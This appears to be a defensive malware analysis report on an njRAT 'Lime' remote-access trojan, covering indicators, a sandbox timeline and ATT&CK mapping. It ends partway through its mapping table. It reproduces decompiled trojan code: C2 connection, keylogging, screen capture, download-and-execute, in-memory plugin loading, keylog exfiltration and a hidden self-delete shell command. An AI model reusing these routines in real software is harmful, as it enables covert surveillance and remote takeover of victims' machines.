<p align="center"><img src="assets/cover.png" alt="MalLab case study - njRAT 0.7d Lime" width="100%"></p>

# Malware Analysis Report: njRAT 0.7d "Lime" Remote-Access Trojan

| | |
|---|---|
| **Case** | MalLab 20261220-164949_NjRat |
| **Report date** | 2026-12-20 (public edition of revision 3) |
| **Sample** | `08d404f0363aaf19a59fac7895f28d28bfa6972df00cded3cd6f3fa0d400dd1c` |
| **ATT&CK version** | MITRE ATT&CK Enterprise **v20.1** (Stealth TA0005 / Defense Impairment TA0112 model) |
| **Analysis** | Static (ILSpy decompilation, capa, FLOSS, DIE) and dynamic (180 s detonation, isolated Windows guest, FakeNet-NG, Sysmon, Procmon, pe-sieve). Debug stage skipped (`plan/run_plan.json#debug.needed=false`). Patched detonation not needed; see Section 3.3 |

> **Public edition.** Produced by an extended MalLab build (FLARE-VM guest, Claude Code agent over MCP) and reviewed by
> the author. Environment-specific hunting content was replaced with generic Splunk / KQL queries; no technical finding
> changed. The sample itself is **not** distributed here - use the hashes. All indicators are **Suspicious** until
> confirmed by threat intelligence or incident response.
>
> Files: [`detections/`](detections) (YARA, Sigma, Suricata) · [`iocs.csv`](iocs.csv) · [`attack_layer.json`](attack_layer.json) (open in [ATT&CK Navigator](https://mitre-attack.github.io/attack-navigator/))

All indicators in this report are **Suspicious** until confirmed by threat intelligence or incident response.
Network indicators are defanged. Evidence labels: **Observed** (telemetry), **Static** (decompiled code, not seen at
runtime), **Inferred** (analyst reasoning). Code snippets are verbatim ILSpy output from
`artifacts/static/dotnet_src/Lime/*.cs`, cited as `File.cs:line`.

Each code snippet, rule and query appears once; other sections refer to it by section number.

---

## 1. Executive summary

The sample is a **njRAT (Bladabindi) 0.7d remote-access trojan** built from the public "Lime" source (NYAN CAT's
re-implementation; the default victim tag "NYAN CAT" is still in this build). It gives a remote operator interactive
control of the host: keystroke logging, screenshots, active-window tracking, download-and-execute of further malware,
self-update / uninstall, and in-memory .NET plugins cached in the registry (Section 5).

It calls home to **`m.juarabet99[.]co` on TCP/443** using njRAT's **cleartext** protocol (not TLS). Before that, this
build makes eight HTTP/HTTPS requests to `m.`, `www.m.`, `c2.m.` and `backdoor.m.juarabet99[.]co`, a block not present
in stock njRAT; the sandbox saw all four hosts resolved and contacted in source-code order, then a fresh lookup of the
C2 host at the moment the raw C2 connect is made (Section 4). The build has **no anti-analysis checks**; the stealth it
has is post-compromise (Section 3). It **does not persist on its own**, so a host that ran it should be treated as fully
attacker-controlled for the infection window.

**Verdict: Malicious-behaviour-observed · Confidence: High.** Reasons: (1) the host / order / protocol sequence coded
in `Program.Main` and `Program.Connect` was executed at runtime (Section 4.2); (2) the complete njRAT 0.7d command set -
keylogging, screen capture, download-and-execute, in-memory plugins - is in the code (Section 5); (3) family-specific
protocol constants and Lime lineage markers (Section 2.2). Severity High: full interactive remote control and keystroke
theft.

**Key indicators (Suspicious):** `c2.m.juarabet99[.]co`, `backdoor.m.juarabet99[.]co`, `m.juarabet99[.]co:443` cleartext,
mutex / registry key `s981slcqvpg7`, sha256 `08d404f0...dd1c` (Section 7.1).

**Do now:** run the hunt plays, IoC sweep first (Section 8) · isolate matching hosts and export
`HKCU\Software\s981slcqvpg7` before cleanup (Section 9.1) · request blocking of the four host names once TI confirms
them (Section 9.3).

---

## 2. Sample profile

What the file is, which family it belongs to, and the configuration it carries; the later sections build on these facts.

### 2.1 Identity

| Attribute | Value |
|---|---|
| SHA-256 | `08d404f0363aaf19a59fac7895f28d28bfa6972df00cded3cd6f3fa0d400dd1c` |
| SHA-1 | `73809ccb8956a77a24e54e0d12654fec1160a983` |
| MD5 | `091452d705182920d645372278811fd8` |
| Imphash | `f34d5f2d4577ed6d9ceec516c1f5a744` (generic .NET stub, not useful for clustering) |
| File type | PE32, GUI, x86, 33,792 bytes |
| Runtime | .NET Framework 4.x (CLR v4.0.30319), VB.NET |
| Internal name | `Stub.exe` (njRAT builder default) |
| Compile time | 2026-12-01 12:51:53 UTC (forgeable) |
| Signature | Unsigned (`sigcheck.csv`) |
| Packing / obfuscation | None. Max section entropy 5.6, no overlay, readable names and plaintext config. Anomaly: a non-standard 4th section `.dnmd` (11,776 bytes) holds a second copy of the .NET metadata strings (FLOSS: every string appears at ~0x4200 in `.text` and again ~13,760 bytes later in `.dnmd`). This is the likely trigger of DIE's "[Obfuscated]" flag; ILSpy is unaffected and its purpose was not determined (Static; see Section 10.1) |

### 2.2 Classification

**Family:** njRAT / Bladabindi, version 0.7d, "Lime" (NYAN CAT) source line · **Type:** remote-access trojan ·
**Confidence:** High, from four independent traits: the DIE signature "NjRAT(0.7D)" (`die.json`); the protocol constants
`|'|'|` separator, `<len>\0` framing and `ll` beacon (Section 5.7.2); the complete 0.7d command set
(`Program.HandleData`, `Program.cs:487-820`; Section 5); and the Lime lineage markers - namespace `Lime`, version
`0.7d`, default victim tag "NYAN CAT" (Section 2.3).

### 2.3 Recovered configuration

Stored in plaintext as static fields (`Program.cs:25-35`):

```csharp
public static string host = "m.juarabet99.co";
public static string port = "443";
public static string registryName = "s981slcqvpg7";
public static string splitter = "|'|'|";
public static string victimName = "TllBTiBDQVQ=";
public static string version = "0.7d";
```

| Setting | Value | Meaning |
|---|---|---|
| C2 host / port | `m.juarabet99[.]co` / `443` | Raw-TCP C2 (protocol/port mismatch) |
| Mutex + registry key | `s981slcqvpg7` | Single instance; `HKCU\Software\s981slcqvpg7` holds `[kl]` and plugins |
| Victim tag | `TllBTiBDQVQ=` → "NYAN CAT" | Lime builder default (operator never changed it) |
| Separator / version | `\|'\|'\|` / `0.7d` | Protocol constant / build version |
| Pre-C2 URLs | `hxxp(s)://{m.,www.m.,c2.m.,backdoor.m.}juarabet99[.]co` | Builder addition; responses ignored |

---

## 3. Anti-analysis and anti-forensics

Before reading the behaviour in Section 4, this section establishes whether the sample hid anything from the sandbox.

### 3.1 Sweep result

Every category of the MalLab anti-analysis playbook (A-E) was checked against the
full decompiled source (2 classes, 1,308 lines), capa, FLOSS and the runtime telemetry.

| # | Category | What was checked | Result | Evidence |
|---|---|---|---|---|
| A | Anti-debugging | `Debugger.IsAttached`/`IsLogging`, `IsDebuggerPresent`, `CheckRemoteDebuggerPresent`, `NtQueryInformationProcess`, PEB reads, `NtSetInformationThread`, exception tricks, `OutputDebugString`, timing deltas | **None present** | grep of `dotnet_src/Lime/*.cs`: no hits; capa: no `anti-analysis/anti-debugging/*` rule matched (`capa.json`) |
| B | Anti-tamper / anti-dump | self-checksum, header wiping, `VirtualProtect`, page guards | **None present** | no such API in P/Invoke list (`Program.cs:1068-1084`, `Keylogger.cs:36-51`); pe-sieve PID 2316: 0 implanted / 0 hdr-modified |
| C | Anti-VM / anti-sandbox | VM strings (VMware/VBox/QEMU), `sbiedll`, WMI `Win32_*`, process-list checks, CPU/RAM/disk/screen size, mouse/idle checks, uptime | **None present** | no strings/APIs in source or FLOSS; **Observed:** PID 2316 touched no VMware/VirtualBox/Sandboxie path or key in 476k procmon rows (`grep` = 0); sample ran normally with VMware Tools installed |
| D | Hook / telemetry bypass | ntdll unhooking, syscalls, ETW/AMSI patching, PPID spoofing, hidden threads | **None present** | managed code only; P/Invokes limited to user32/kernel32 `GetVolumeInformationA`/avicap32/ntdll `NtSetInformationProcess` (declared, never called) |
| E | Stalling / guardrails | long sleeps, geofence, keyed decryption | **None.** Sleeps are short functional waits (100 ms, 1-5 s). `ToUnicodeEx` + keyboard layout is used to translate keystrokes, not to geofence | `Program.cs:74,138,159,883`; `Keylogger.cs` |

**Conclusion (Static + Observed):** the build has **no execution-gating anti-analysis**. The baseline detonation
was not suppressed by evasion; what limited it was the lab network (see Section 10.1).

### 3.2 Anti-forensic and stealth features (present, not gating)

These features do not block analysis; they hide the implant from defenders after infection. **Bypass** is not
applicable to any of them, because none prevents execution, so nothing was patched. This section is the home of their
code; Section 5 points here. The keylogger's hook-less polling design, which avoids `SetWindowsHookEx` monitoring, is
described with its code in Section 5.6.1.

#### 3.2.1 In-memory plugin loading - T1620 Reflective Code Loading (Stealth)

```csharp
// Program.cs:444-459  Program.Plugin
public static object Plugin(byte[] b, string c)
{
    Module[] modules = Assembly.Load(b).GetModules();
    foreach (Module module in modules)
    {
        Type[] types = module.GetTypes();
        foreach (Type type in types)
        {
            if (type.FullName.EndsWith("." + c))
            {
                return module.Assembly.CreateInstance(type.FullName);
```

**How it works:** the operator pushes a gzip-compressed .NET assembly over the C2 socket. `Assembly.Load(byte[])`
maps it straight from memory; no file is written, so file-based AV never scans it. The code then picks the type whose
name ends in `.A` (the `inv` handler passes `"A"`, `Program.cs:583`) and instantiates it.
**Runtime:** not exercised (no C2 session).

#### 3.2.2 Plugins and keylog stored in the registry - T1027.011 Fileless Storage (Stealth)

```csharp
// Program.cs:577-583  HandleData case "inv"
array6 = DecompressGzip(memoryStream3.ToArray());
SaveValueOnRegistry(array[1], array6, RegistryValueKind.Binary);
...
object objectValue2 = RuntimeHelpers.GetObjectValue(Plugin(array6, "A"));
```

**How it works:** the decompressed plugin is cached as a `REG_BINARY` value named by its 32-character ID under
`HKCU\Software\s981slcqvpg7`, and reloaded from there on later `inv`/`ret` commands. The keylogger mirrors its buffer
to the value `[kl]` in the same key (`Keylogger.cs:32,213`). Payloads therefore live in the registry, not on disk.
**Runtime:** not observed (no C2 session; the keylog flush needs key presses).

#### 3.2.3 Self-deleting uninstaller - T1070.004 File Deletion, T1059.003 Windows Command Shell, T1564.003 Hidden Window

```csharp
// Program.cs:461-485  Program.Uninstall
Registry.CurrentUser.OpenSubKey("Software", writable: true).DeleteSubKeyTree(registryName);
...
Interaction.Shell("cmd.exe /C Y /N /D Y /T 1 & Del \"" + currentAssemblyFileInfo.FullName + "\"", AppWinStyle.Hide);
...
Environment.Exit(0);
```

**How it works:** on `un ~` (or after `up`), it deletes its registry key (keylog + plugins), then starts a **hidden**
`cmd.exe` that deletes the executable and exits. `/C Y /N /D Y /T 1` are `choice.exe` arguments with the word
`choice` missing (a known Lime bug): cmd fails on `Y`, runs `Del` immediately and races the implant's own exit, so the
file can survive. The exact command line is a high-fidelity detection string.
`Interaction.Shell` runs `cmd.exe` (T1059.003) with `AppWinStyle.Hide`, so no console window appears (T1564.003).
**Runtime:** not exercised (requires `un ~` / `up` from the operator).

#### 3.2.4 Working-set trimming (cosmetic, not mapped)

```csharp
// Program.cs:168-175  Program.Start heartbeat loop
if (num == 5)
{
    try { Process.GetCurrentProcess().MinWorkingSet = (IntPtr)1024; } catch { }
}
```

**How it works:** setting the minimum working set makes Windows trim the process's resident memory, so it looks
small in Task Manager. It does not hide the process; no ATT&CK technique is claimed for it.

#### 3.2.5 Dormant "critical process" feature (not mapped)

`NtSetInformationProcess` is declared (`Program.cs:1068-1069`) but has **no call site**. Stock njRAT uses it to mark
itself critical (killing it blue-screens the host). The builder option was off in this build.

### 3.3 Baseline vs patched detonation

| Item | Status |
|---|---|
| Patch plan | **Not created** - nothing to neutralise (the sweep in Section 3.1 found no gating check) |
| Patched detonation | **Not run** - no patch plan was needed |
| Baseline vs patched comparison | **N/A.** The baseline run already executed the code paths up to the C2 connect (see the process-flow diagram in Section 4.1). The parts it did not show (C2 session, mutex/registry writes) were blocked by the lab network and the 180 s window, **not by evasion** |
| Checks left un-neutralised | None |

### 3.4 Checks left un-neutralised

None: no gating check exists (Section 3.1).

---

## 4. Behavioural analysis

With no evasion in play (Section 3), the detonation shows the build's real start-up sequence up to the C2 connect.

### 4.1 Process-flow diagram

Built only from dynamic evidence (Sysmon EID 22 / `dns.tsv`, `procmon.csv`, `run_meta.json`, pe-sieve).

```mermaid
flowchart TD
  L(["MalLab runner<br/>launch method=exe, elevated<br/>run_meta.json 10:04:31Z"]) -->|"starts (run_meta.launch.pid)"| P1["08d404f0...dd1c.exe<br/>PID 2316 (.NET 4.x, x86)"]
  P1 -->|"loads CLR (procmon CreateFile clr.dll)"| CLR[/"C:\Windows\Microsoft.NET\Framework\v4.0.30319\clr.dll"/]
  P1 -->|"reads (procmon CreateFile x8)"| HOSTS[/"C:\Windows\System32\drivers\etc\hosts"/]
  P1 -->|"10:04:49 DNS A (Sysmon 22 / dns.tsv)"| D1(("m.juarabet99[.]co"))
  D1 -->|"10:04:50 TCP :80 SYN retries (procmon TCP Reconnect x4)"| H1(("m.juarabet99[.]co:80<br/>HTTP GET #1"))
  P1 -->|"10:05:11 DNS + 10:05:12 TCP :443"| H2(("m.juarabet99[.]co:443<br/>HTTPS GET #2"))
  P1 -->|"10:05:32 / 10:05:53 DNS + TCP :80 / :443"| H3(("www.m.juarabet99[.]co<br/>GET #3-#4"))
  P1 -->|"10:06:14 / 10:06:35 DNS + TCP :80 / :443"| H4(("c2.m.juarabet99[.]co<br/>GET #5-#6"))
  P1 -->|"10:06:56 / 10:07:17 DNS + TCP :80 / :443"| H5(("backdoor.m.juarabet99[.]co<br/>GET #7-#8"))
  P1 -->|"10:07:48 DNS A again = Connect() (dns.tsv row 12)"| C2(("m.juarabet99[.]co:443<br/>raw njRAT TCP C2<br/>handshake not captured"))
  P1 -.->|"no child process, no file write, no autorun (dynamic_summary counts)"| NONE["no persistence / no drop<br/>observed in 180 s"]
  P1 -->|"pe-sieve scan: 1 patched module = clr.dll JIT stubs"| PS["pe-sieve: no injection,<br/>no implanted PE/shellcode"]
  AA{"anti-debug / anti-VM /<br/>anti-sandbox checks?"} -.->|"none in code; no VM-artefact access by PID 2316 in procmon"| P1

  classDef process fill:#e8f0fe,stroke:#3b6fd8,color:#111
  classDef file fill:#fff4e0,stroke:#c98a00,color:#111
  classDef network fill:#fde8e8,stroke:#c62828,color:#111
  classDef check fill:#eeeeee,stroke:#555,stroke-dasharray: 4 2,color:#111
  classDef note fill:#f5f5f5,stroke:#999,color:#111
  class L,P1 process
  class CLR,HOSTS file
  class D1,H1,H2,H3,H4,H5,C2 network
  class AA check
  class NONE,PS note
```

Legend: blue = process, orange = file, red = network endpoint (requested names; FakeNet's lab answer
192.0.2.123 is not an indicator), grey dashed = anti-analysis decision (none present) / absence notes. No node is
"revealed by patching" because no patched run was needed.

### 4.2 Execution timeline

Steps marked with their evidence label. Times are guest UTC on 2026-12-20.

1. **10:04:31-33 - Launch (Observed).** Runner starts the sample elevated, PID 2316 (`run_meta.json#launch`,
   `dynamic_summary.md` process tree). The .NET 4 CLR loads (`procmon.csv` CreateFile `clr.dll`).
2. **10:04:49-10:07:19 - Pre-C2 web requests (Observed).** `Program.Main` (`Program.cs:56-125`) performs 8
   `WebClient.DownloadString` calls: HTTP then HTTPS for `m.`, `www.m.`, `c2.m.`, `backdoor.m.juarabet99[.]co`.
   DNS rows in `dns.tsv` at 10:04:49, 10:05:11, 10:05:32, 10:05:53, 10:06:14, 10:06:35, 10:06:56, 10:07:17, each
   followed one second later by a TCP connect to :80 or :443 (`procmon.csv` "TCP Reconnect", PID 2316). ~21 s spacing
   = TCP connect timeout per request (no lab gateway).
3. **~10:07:40 - `Program.Start` (Static; timing Inferred).** HKCU value `di="!"` + 5 s sleep (`Program.cs:129-139`),
   mutex `s981slcqvpg7` (`:141`), `Receive` and keylogger threads (`:146-153`). Not visible: Procmon capture ended
   around this point (last PID 2316 row 10:07:36).
4. **10:07:48 - C2 connect (Observed DNS; session not captured).** Fresh DNS A for `m.juarabet99[.]co` (`dns.tsv`
   row 12) matches `Program.Connect` (`Program.cs:880-918`): 2 s wait, `TcpClient.Connect(host, 443)`.
5. **10:07:48 → end - Reconnect loop (Static/Observed).** `Receive` retries `Connect()` until it succeeds; on success
   it would send the `ll` beacon (`GetInfo`) and `inf` message, described in Section 4.3.
6. **End of run (Observed).** Process alive, no child process, no file written, no autorun change
   (`dynamic_summary.md` counts: tree_processes 1 unique PID, files_created 0, new_autoruns 0). pe-sieve: no
   injection (see Section 4.1).

### 4.3 Network and C2

What the build requested on the network (FakeNet answered everything, so only the *requested* values are indicators):

- Pre-C2: `hxxp://` and `hxxps://` + `m.` / `www.m.` / `c2.m.` / `backdoor.m.` + `juarabet99[.]co` - **Observed** (DNS +
  TCP SYN). HTTP request content not captured (TCP never completed).
- C2: `m.juarabet99[.]co:443/tcp`, raw njRAT protocol, **not TLS** - **Static**; connect attempt DNS **Observed**.
- Framing: `<ASCII decimal length> 0x00 <payload>`; fields split by `|'|'|`; binary tails gzip (`0x1F`).
- Beacon: client's first bytes are `<digits>\0ll|'|'|TllBTiBDQVRf...` (Base64 of `NYAN CAT_`).
- Reconnect: `Connect()` sleeps 2 s per attempt and retries indefinitely.
- FakeNet answered DNS with a lab address (192.0.2.123); it is excluded from IOCs.

**Code-derived continuation (Static, not observed)** - what follows the C2 connect according to the source:

```mermaid
sequenceDiagram
  autonumber
  participant I as Implant PID 2316
  participant R as HKCU registry
  participant C as C2 m.juarabet99[.]co port 443 (raw TCP)
  I->>R: SetValue HKCU di = "!" (Program.cs:133)
  I->>I: Mutex s981slcqvpg7 (Program.cs:141)
  I->>C: TcpClient.Connect (Program.cs:918)
  I->>C: len NUL "ll" beacon - tag_volserial, host, user, OS, cam, 0.7d, window, plugin IDs (GetInfo)
  I->>C: len NUL "inf" + Base64(tag, host:port, exe dir, exe name) (Program.cs:924-941)
  loop every ~8 s while connected
    I->>C: "act" + active window title on change (Program.cs:178-187)
  end
  C->>I: commands kl / CAP / rn / up / inv / ret / Ex / PLG / prof / un / ll
  I->>R: keylog -> HKCU\Software\s981slcqvpg7\[kl]; plugins -> REG_BINARY values
  I->>C: kl Base64(keylog), CAP JPEG, MSG status, pl plugin status
```

---

## 5. Capabilities

The behaviour in Section 4 and the features the run could not reach come from the following capabilities, grouped by
ATT&CK v20.1 tactic in kill-chain order. Each sub-section is the only place its code appears.

### 5.1 Execution

#### 5.1.1 Calls to Win32 through P/Invoke - T1106 Native API

**Status:** Static · **Evidence:** P/Invoke declarations `Program.cs:1068-1084`, `Keylogger.cs:36-51`.

```csharp
[DllImport("kernel32", CharSet = CharSet.Ansi, EntryPoint = "GetVolumeInformationA", ...)]
private static extern int GetVolumeInformation(...);
[DllImport("avicap32.dll", ...)]
public static extern bool capGetDriverDescriptionA(...);
[DllImport("user32.dll", ...)]
public static extern IntPtr GetForegroundWindow();
```

**How it works:** the managed stub calls Win32 directly via P/Invoke for the volume serial (victim ID), webcam
driver enumeration, foreground window title and `GetAsyncKeyState`/`ToUnicodeEx` (keylogger).
**Runtime confirmation:** not individually confirmed (no API trace in this lab).

#### 5.1.2 Hidden command shell - T1059.003 Windows Command Shell

See Section 3.2.3 (hidden `cmd.exe` used by the self-delete uninstaller).

### 5.2 Persistence

None in this build. No Run key, Startup copy, service, task or self-copy (grep of source: no hits;
**Observed:** `persistence_diff.json` / new_autoruns = 0). The `HKCU\di` value is a start marker, not autostart.

### 5.3 Stealth

| Technique | Where its code and explanation are |
|---|---|
| T1620 Reflective Code Loading | Section 3.2.1 |
| T1027.011 Fileless Storage | Section 3.2.2 |
| T1070.004 File Deletion, T1564.003 Hidden Window | Section 3.2.3 |

### 5.4 Defense Impairment

#### 5.4.1 Registry marker, store and clean-up - T1112 Modify Registry

**Status:** Static · **Evidence:** `Program.cs:133`, `SaveValueOnRegistry` `:220-232`, `DeleteValueFromRegistry` `:195-205`, `Uninstall` `:465`.

```csharp
Registry.CurrentUser.SetValue("di", "!");                                   // Start(), :133
using RegistryKey registryKey = Registry.CurrentUser.CreateSubKey("Software\\" + registryName,
                                    RegistryKeyPermissionCheck.ReadWriteSubTree);   // :199
...
Registry.CurrentUser.OpenSubKey("Software", writable: true).DeleteSubKeyTree(registryName); // :465
```

**How it works:** writes a marker value at the root of HKCU, creates/updates `HKCU\Software\s981slcqvpg7` for keylog,
plugins and operator `prof` values, and deletes the whole key on uninstall to remove traces. (ATT&CK v20.1 lists
T1112 under Defense Impairment.)
**Runtime confirmation:** not observed - `Start()` began as the Procmon capture ended (last PID 2316 row 10:07:36).

### 5.5 Discovery

#### 5.5.1 Active-window tracking - T1010 Application Window Discovery

**Status:** Static · **Evidence:** `Program.Start` `Program.cs:178-187`.

```csharp
if (num >= 8)
{
    num = 0;
    string foregroundWindowTitle = GetForegroundWindowTitle();
    if (Operators.CompareString(left, foregroundWindowTitle, TextCompare: false) != 0)
    {
        left = foregroundWindowTitle;
        Send("act" + splitter + foregroundWindowTitle);
    }
}
```

**How it works:** the 1-second heartbeat reads the foreground window title (`GetForegroundWindow` + `GetWindowTextA`)
every ~8 s and pushes it to the operator as `act` whenever it changes. **Runtime confirmation:** not observed.

#### 5.5.2 Victim fingerprint - T1082 System Information Discovery and T1033 System Owner/User Discovery

**Status:** Static · **Evidence:** `GetInfo` `Program.cs:234-333`, `GetHWID` `:424-441`.

```csharp
text = text + Environment.MachineName + splitter;      // T1082
text = text + Environment.UserName + splitter;         // T1033
text += new Computer().Info.OSFullName;                // T1082
...(!Environment.GetFolderPath(Environment.SpecialFolder.ProgramFiles).Contains("x86")) ? " x86" : " x64"
...
GetVolumeInformation(ref lpRootPathName, ..., ref lpVolumeSerialNumber, ...);
return Conversion.Hex(lpVolumeSerialNumber);           // victim ID
```

**How it works:** builds the `ll` beacon from computer name, user name, OS name + service pack, architecture
(inferred from whether "Program Files" contains "x86") and the system-volume serial in hex.
**Runtime confirmation:** not observed (beacon not captured).

#### 5.5.3 Webcam presence check - T1120 Peripheral Device Discovery

**Status:** Static · **Evidence:** `SearchForCam` `Program.cs:376-403` (`capGetDriverDescriptionA`, `avicap32.dll`).
**How it works:** enumerates video-capture drivers; the beacon reports `Yes`/`No` so the operator's panel can offer
webcam features. **Runtime confirmation:** not observed.

### 5.6 Collection

#### 5.6.1 Hook-less polling keylogger - T1056.001 Keylogging

**Status:** Static · **Evidence:** `Keylogger.WRK` `Keylogger.cs:177-221`.

```csharp
// Keylogger.cs:189-204  Keylogger.WRK
do
{
    if ((GetAsyncKeyState(num2) == -32767) & !keyboard.CtrlKeyDown)
    {
        Keys k = unchecked((Keys)num2);
        string text = Fix(k);
        ...
    num2++;
}
while (num2 <= 255);
...
Thread.Sleep(1);
```

**How it works:** instead of `SetWindowsHookEx` (watched by many EDRs), it polls all 256 virtual keys every ~1 ms
with `GetAsyncKeyState`; `-32767` (0x8001) means "pressed since last call". Characters are translated with the user's
layout. It is a design choice that lowers detection, mapped under T1056.001.

```csharp
// Keylogger.cs:205-214
if (num == 1000)
{
    num = 0;
    int num3 = Conversions.ToInteger("20") * 1024;
    if (Logs.Length > num3)
    {
        Logs = Logs.Remove(0, Logs.Length - num3);
    }
    Program.SaveValueOnRegistry(vn, Logs, RegistryValueKind.String);   // vn = "[kl]"
}
```

**How it works:** every ~1,000 polling cycles (~1-2 s) the log is trimmed to the last 20 KB and saved to the `[kl]`
registry value; `kl` from the operator uploads it Base64-encoded. Window-title headers are inserted on focus change
(`AV()`).
**Runtime confirmation:** not observed (no key presses in the guest).

#### 5.6.2 Screen capture - T1113 Screen Capture

**Status:** Static · **Evidence:** case `CAP` `Program.cs:627-675`.

```csharp
Bitmap bitmap = new Bitmap(Screen.PrimaryScreen.Bounds.Width, Screen.PrimaryScreen.Bounds.Height, PixelFormat.Format16bppRgb555);
Graphics graphics = Graphics.FromImage(bitmap);
...
graphics2.CopyFromScreen(sourceX, sourceY, destinationX, destinationY, blockRegionSize, CopyPixelOperation.SourceCopy);
...
bitmap2.Save(memoryStream2, ImageFormat.Jpeg);
string left = CreateHash(memoryStream2.ToArray());
if (Operators.CompareString(left, lastCapturedImage, TextCompare: false) != 0)
```

**How it works:** copies the primary screen (cursor drawn in), scales to the operator-requested size, encodes JPEG,
and only sends it when its MD5 differs from the previous frame - a cheap live view.
**Runtime confirmation:** not exercised.

### 5.7 Command and Control

#### 5.7.1 Pre-C2 web requests - T1071.001 Web Protocols

**Status:** Observed · **Evidence:** `Program.Main`, `Program.cs:56-125`; `artifacts/dynamic/net/dns.tsv` rows 3-10; `procmon.csv` "TCP Reconnect" PID 2316.

```csharp
// Program.cs:58-74 (pattern repeated for www.m., c2.m., backdoor.m.)
try
{
    new WebClient().DownloadString("http://m.juarabet99.co");
}
catch
{
}
try
{
    new WebClient().DownloadString("https://m.juarabet99.co");
}
catch
{
}
Thread.Sleep(100);
```

**How it works:** `WebClient.DownloadString` issues an HTTP(S) GET through WinINet/WinHTTP. Each call is wrapped in
an empty `catch`, so a failure never stops execution, and the response string is discarded. The 4 hosts are hit HTTP
then HTTPS with a 100 ms pause between pairs, before `Start()` initialises the RAT.
**Runtime confirmation:** Observed. DNS for each host twice, in source order (10:04:49 → 10:07:17), each followed by a
TCP connect to :80 then :443 one second later; ~21 s per request = TCP timeout (no lab gateway).

#### 5.7.2 Raw-TCP C2 with length-prefixed frames - T1095 Non-Application Layer Protocol

**Status:** Static (connect DNS Observed) · **Evidence:** `Program.Connect` `Program.cs:880-952`, `Program.Send` `:833-872`.

```csharp
// Program.cs:913-920  Connect
tcpSocket = new TcpClient();
tcpSocket.ReceiveBufferSize = 204800;
tcpSocket.SendBufferSize = 204800;
tcpSocket.Client.SendTimeout = 10000;
tcpSocket.Client.ReceiveTimeout = 10000;
tcpSocket.Connect(host, Conversions.ToInteger(port));
isConnected = true;
Send(GetInfo());

// Program.cs:848-852  Send(byte[])
string S = b.Length + "\0";
byte[] array = StringToBytes(ref S);
memoryStream.Write(array, 0, array.Length);
memoryStream.Write(b, 0, b.Length);
tcpSocket.Client.Send(memoryStream.ToArray(), 0, checked((int)memoryStream.Length), SocketFlags.None);
```

**How it works:** a plain `TcpClient` socket (no TLS stream) carries a custom protocol: each message is the payload
length in ASCII decimal, a NUL byte, then the payload. The first message is the `GetInfo()` beacon.
**Runtime confirmation:** partial. The DNS lookup of the C2 host at 10:07:48 matches the `Connect()` call; the TCP
session was not captured (no gateway).

#### 5.7.3 Cleartext protocol on port 443 - T1571 Non-Standard Port

**Status:** Static · **Evidence:** `Program.cs:27` and `:918`.

```csharp
public static string port = "443";
...
tcpSocket.Connect(host, Conversions.ToInteger(port));
```

**How it works:** the cleartext njRAT protocol is sent to 443, the HTTPS port, without a TLS handshake, so naive
port-based allow-lists treat it as web traffic. The protocol/port mismatch is the detection opportunity.
**Runtime confirmation:** not confirmed (session not captured).

#### 5.7.4 Base64 fields - T1132.001 Standard Encoding

**Status:** Static · **Evidence:** `GetInfo` `Program.cs:241-244`; `Connect` `:924-941`.

```csharp
string s = Base64ToString(ref victimName) + "_" + GetHWID();
text = text2 + StringToBase64(ref s) + splitter;
...
Send("inf" + splitter + StringToBase64(ref empty));
```

**How it works:** the victim ID (`"NYAN CAT_" + volume serial`), the `inf` block and keylog uploads (`kl`) are
Base64-encoded inside the `|'|'|`-separated fields.
**Runtime confirmation:** not confirmed.

#### 5.7.5 Download and execute - T1105 Ingress Tool Transfer

**Status:** Static · **Evidence:** `HandleData` case `rn` `Program.cs:517-565`, case `up` `:709-755`.

```csharp
// case "rn"
if (array[2][0] == '\u001f')
{   ... bytes = DecompressGzip(obj7.ToArray()); }      // file pushed over the socket (gzip)
else
{   WebClient webClient2 = new WebClient();
    bytes = webClient2.DownloadData(array[2]); }      // or downloaded from a URL
Send("bla");
string text2 = Path.GetTempFileName() + "." + array[1];
File.WriteAllBytes(text2, bytes);
Process.Start(text2);
```

**How it works:** the operator either sends a gzip blob (first byte `0x1F`) or a URL. The bytes are written to
`%TEMP%\tmpXXXX.tmp.<ext>` and started with `Process.Start`. `up` does the same with `.exe`, passes `..` as argument,
then calls `Uninstall()` to replace itself.
**Runtime confirmation:** not exercised (no C2 session).

### 5.8 Exfiltration

#### 5.8.1 Data back over the C2 socket - T1041 Exfiltration Over C2 Channel

**Status:** Static · **Evidence:** case `kl` `Program.cs:499-501`, `CAP` send `:665-675`.

```csharp
case "kl":
    Send("kl" + splitter + StringToBase64(ref keylogger.Logs));
    break;
```

**How it works:** keylog, screenshots, fingerprint and window titles all go back over the same TCP C2 socket; there
is no separate exfiltration channel. **Runtime confirmation:** not exercised.

---

## 6. MITRE ATT&CK v20.1 mapping and coverage

Every technique from Sections 3 and 5 in one table: where it is explained, what detects it (Section 7), which hunt play
looks for it (Section 8), and what is still missing. IoC ids (I-nn) refer to Section 7.1.

| Tactic | Technique | Status | Explained in | Detected by (Section 7) | Hunted by (Section 8) | Gap |
|---|---|---|---|---|---|---|
| Execution | T1106 Native API | Static | 5.1.1 | YARA rule 2 (`$cam`) | not hunted | Not detectable on its own |
| Execution | T1059.003 Windows Command Shell | Static | 3.2.3 | YARA rule 2 (`$selfdel`); Sigma 7.3.3; I-11 | not hunted (candidate follow-up, Sigma 7.3.3) | - |
| Stealth | T1620 Reflective Code Loading | Static | 3.2.1 | - | not hunted (CLR / ETW telemetry rarely collected) | Needs CLR / ETW `Assembly.Load` telemetry |
| Stealth | T1027.011 Fileless Storage | Static | 3.2.2 | Sigma 7.3.2 (build key); I-09 | Play 002 | No generic large-`REG_BINARY` rule |
| Stealth | T1070.004 File Deletion | Static | 3.2.3 | YARA rule 2; Sigma 7.3.3; I-11 | not hunted (candidate follow-up) | - |
| Stealth | T1564.003 Hidden Window | Static | 3.2.3 | Sigma 7.3.3 (hidden `cmd.exe`) | not hunted | - |
| Defense Impairment | T1112 Modify Registry | Static | 5.4.1 | YARA rule 1 (`$mutex`); Sigma 7.3.2; I-07, I-10 | Play 002 (includes `HKCU\di`) | No Sigma rule for `HKCU\di` |
| Discovery | T1010 Application Window Discovery | Static | 5.5.1 | - | not hunted | Low detection value |
| Discovery | T1082 System Information Discovery | Static | 5.5.2 | - | not hunted | Low detection value |
| Discovery | T1033 System Owner/User Discovery | Static | 5.5.2 | - | not hunted | Low detection value |
| Discovery | T1120 Peripheral Device Discovery | Static | 5.5.3 | YARA rule 2 (`$cam`) | not hunted | Low detection value |
